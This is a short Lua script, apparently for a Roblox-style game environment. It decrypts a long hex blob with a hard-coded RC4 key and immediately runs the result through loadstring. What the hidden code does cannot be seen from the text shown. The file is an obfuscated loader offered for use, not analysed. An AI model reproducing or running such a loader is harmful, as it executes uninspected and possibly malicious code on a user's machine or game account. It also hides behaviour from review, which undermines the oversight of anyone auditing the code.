--[[ ⚓ El Capitan on top ]]
local k="e0dbf3f34eab1c3413609cf0bd50e6befa0114d881108e7ec527ac7d2cbab185"
local d="65a6d0c80893ea9c17b1a40d4975bd5c72346052368daafd61cb99d8b0ea2d33368a2e3b923642158f96e70e20e32d57f08e189361b27696a5b9c5da9d1d3619047a1dd1d90777e3a9d0ae74601ff11d3ad0c929adacf99268a0b9787b0da9daa5c70c75a5cf458751c9bd9e1656f8f47ed30aa4fc0c024921602d23d358a793bc064571394e9255ec92190c0c5c85734202906894487fc7a4bd440613a491f16984ba3efaacf419327583fc0881687492c8ae174e22c4a1b0318bace5a3c017b6cbc1ebc774f9e2f603bce318e87e9c4641e22c5f1ea033ea8697a6e73044d75631a781121f4ea442f7b0a616eb7747e1456bfec3913cd835825eed8313df32f660d5df3bf935c18261fe6e16eb111e812c79ca0079e8b8ee60f263c723901f863bd4b4f219cb2f506099f2ab7a30e92440c16de84cd05ef549f47583d9dee792d9a3d879f5d3af45c3660e91039c3b9378331db66fadaeccdfab806a5e59dfedbf4b97f096d71387fbe4428079433090338882da536808eeb3ef5cbadd93e751ef9117f1f20aef7b9cb5e3a1cbbf0be26bad960b98b635cbe50dbef7f86f599a48527306b56c4b396a26a4c083be91fa1a29de87a96908774125fc7837c550023869d8cd5cf466e112f4df75193be142b2add9086ed41d93ff7c7820961e8593b05e"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
